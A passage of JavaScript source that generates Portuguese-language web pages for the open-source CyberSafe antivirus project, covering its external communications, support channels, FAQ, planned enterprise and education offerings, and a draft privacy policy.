<h2>Dados</h2><p>A análise é local. Os ficheiros não saem do computador. A consulta de reputação, se a ativar, envia só o hash.</p>
<h2>Comunicações externas</h2><ul><li>Atualização das assinaturas do ClamAV.</li><li>Consulta de reputação por hash: opcional, desligada por omissão.</li><li>MATRIX com fornecedor externo: só se o configurar.</li><li>Verificação de atualizações.</li></ul>
<h2>Código e licenças</h2><p>Código aberto sob licença MIT. Os avisos de terceiros são publicados com cada pacote. Componentes com licenças incompatíveis com a redistribuição foram removidos.</p>
<h2>Builds</h2><p>Os pacotes são produzidos pela CI do GitHub. A separação entre edições é verificada automaticamente.</p>
<h2>Telemetria</h2><p>Não existe telemetria. Ver a <a href="privacidade.html">política de privacidade</a>.</p>
</div>`),

  page('apoiar.html', 'Apoiar o projeto', 'Formas de apoiar o desenvolvimento do CyberSafe.', `
${head('Apoiar o projeto', 'O núcleo de proteção é gratuito e vai continuar assim. Os apoios pagam tempo de desenvolvimento, infraestrutura e a assinatura de código.')}
<div class="note" role="note"><p>Ainda não há nenhuma forma de pagamento ativa. Esta página descreve o que está a ser preparado.</p></div>
<ul class="rows">
<li><strong>Contribuir</strong><span>Código, testes, traduções e relatórios de erros no <a href="${REPO}">GitHub</a>.</span>${S.live}</li>
<li><strong>GitHub Sponsors</strong><span>Apoio mensal ou pontual através do GitHub.</span>${S.plan}</li>
<li><strong>Supporter</strong><span>Reconhecimento para quem apoia, sem bloquear proteção.</span>${S.plan}</li>
<li><strong>Donativos</strong><span>Contribuição pontual.</span>${S.plan}</li>
</ul>`),

  page('suporte.html', 'Suporte', 'Onde pedir ajuda com o CyberSafe e como reportar problemas.', `
${head('Suporte', 'Escolha o caminho que corresponde ao problema.')}
<h2 class="sr-only">Caminhos de suporte</h2>
<div class="bento">
<article class="tile w6"><h3>Algo não funciona</h3><p>Abra uma <a href="${REPO}/issues">issue no GitHub</a> com a versão, o sistema operativo e os passos para repetir o problema.</p></article>
<article class="tile w6"><h3>Encontrou uma vulnerabilidade</h3><p>Siga o <a href="${REPO}/blob/main/SECURITY.md">SECURITY.md</a>. Não a publique numa issue.</p></article>
<article class="tile w6"><h3>Tem uma dúvida</h3><p>Veja as <a href="faq.html">perguntas frequentes</a> e a <a href="documentacao.html">documentação</a>.</p></article>
<article class="tile w6"><h3>Suporte profissional</h3><p>Planeado. Ainda não disponível.</p></article>
</div>`),

  page('faq.html', 'Perguntas frequentes', 'Respostas às perguntas mais comuns sobre o CyberSafe.', `
${head('Perguntas frequentes')}
<details><summary>O CyberSafe substitui o antivírus do sistema?</summary><p>Não. É um projeto em desenvolvimento e as versões atuais são de teste. Mantenha a proteção do sistema ativa.</p></details>
<details><summary>É gratuito?</summary><p>Sim. O núcleo de proteção é gratuito e de código aberto, sem bloqueios artificiais.</p></details>
<details><summary>Envia os meus ficheiros para a internet?</summary><p>Não. A análise é local. A consulta opcional de reputação envia apenas o hash do ficheiro.</p></details>
<details><summary>Porque é que o Windows mostra um aviso ao instalar?</summary><p>Porque o instalador ainda não tem assinatura de código. O pedido ao SignPath Foundation está em análise.</p></details>
<details><summary>Funciona num computador antigo?</summary><p>A aplicação tem perfis Económico e Ultra Lite, e o perfil Automático escolhe-os em computadores com pouca memória. Este site também tem um modo de efeitos leves, no rodapé.</p></details>
<details><summary>Que dados recolhe?</summary><p>Nenhuns por omissão. Não existe telemetria.</p></details>`),

  page('empresas.html', 'Empresas', 'O que está planeado para organizações.', `
${head('Empresas', 'Planeado: gestão de vários computadores, relatórios e suporte profissional. Ainda não há serviço comercial ativo.')}
<ul class="rows">
<li><strong>Gestão central</strong><span>Estado de proteção de vários computadores num só sítio.</span>${S.plan}</li>
<li><strong>Relatórios</strong><span>Exportação de análises e eventos.</span>${S.plan}</li>
<li><strong>Suporte</strong><span>Com prazo de resposta definido.</span>${S.plan}</li>
</ul>
<p style="margin-top:var(--s-5)">Para uso profissional hoje, a edição Professional é igual à Community sem a consulta pública ao VirusTotal. <a href="edicoes.html">Comparar edições</a></p>`),

  page('educacao.html', 'Educação', 'O que está planeado para escolas e formação.', `
${head('Educação', 'O projeto nasceu numa Prova de Aptidão Profissional. A área de educação quer devolver esse trabalho às escolas.')}
<ul class="rows">
<li><strong>Simulador de Phishing</strong><span>Treino com ligações de exemplo, já incluído na aplicação.</span>${S.exp}</li>
<li><strong>Materiais em português</strong><span>Guias de sensibilização para aulas.</span>${S.plan}</li>
<li><strong>Licenças para escolas</strong><span>Condições para uso em sala de aula.</span>${S.plan}</li>
</ul>`),

  page('privacidade.html', 'Privacidade', 'Rascunho da política de privacidade do CyberSafe e deste site.', `
${head('Política de privacidade', 'Rascunho para revisão jurídica. Ainda não está em vigor.')}
<div class="reading">
<h2>A aplicação</h2><p>O CyberSafe Assistant funciona localmente. Não envia ficheiros nem telemetria. A consulta opcional por hash a serviços externos só acontece com consentimento explícito e envia apenas o hash.</p>
<h2>Este site</h2><p>Não usa cookies de rastreio nem ferramentas de análise. A preferência de efeitos visuais fica guardada só no seu browser.</p>
<h2>Serviços pagos futuros</h2><p>Se existirem contas, serão tratados apenas os dados necessários ao serviço, de acordo com o RGPD, com direitos de acesso, retificação, portabilidade e eliminação.</p>
<h2>Contacto</h2><p>Através das <a href="${REPO}/issues">issues do repositório</a>, até haver um contacto dedicado.</p>
</div>`),

  page('404.html', 'Página não encontrada', 'A página pedida não existe.', `
<section class="hero" style="min-height:60vh"><div class="hero-copy"><h1>Esta página não existe</h1><p class="lede">O endereço pode estar errado ou a página pode ter mudado de sítio.</p>
<div class="actions"><a class="btn btn-primary" href="index.html">Ir para o início</a><a class="btn btn-ghost" href="documentacao.html">Pesquisar na documentação</a></div></div>
<div class="hero-stage" style="max-width:320px">${orbital(false)}</div></section>`),
];
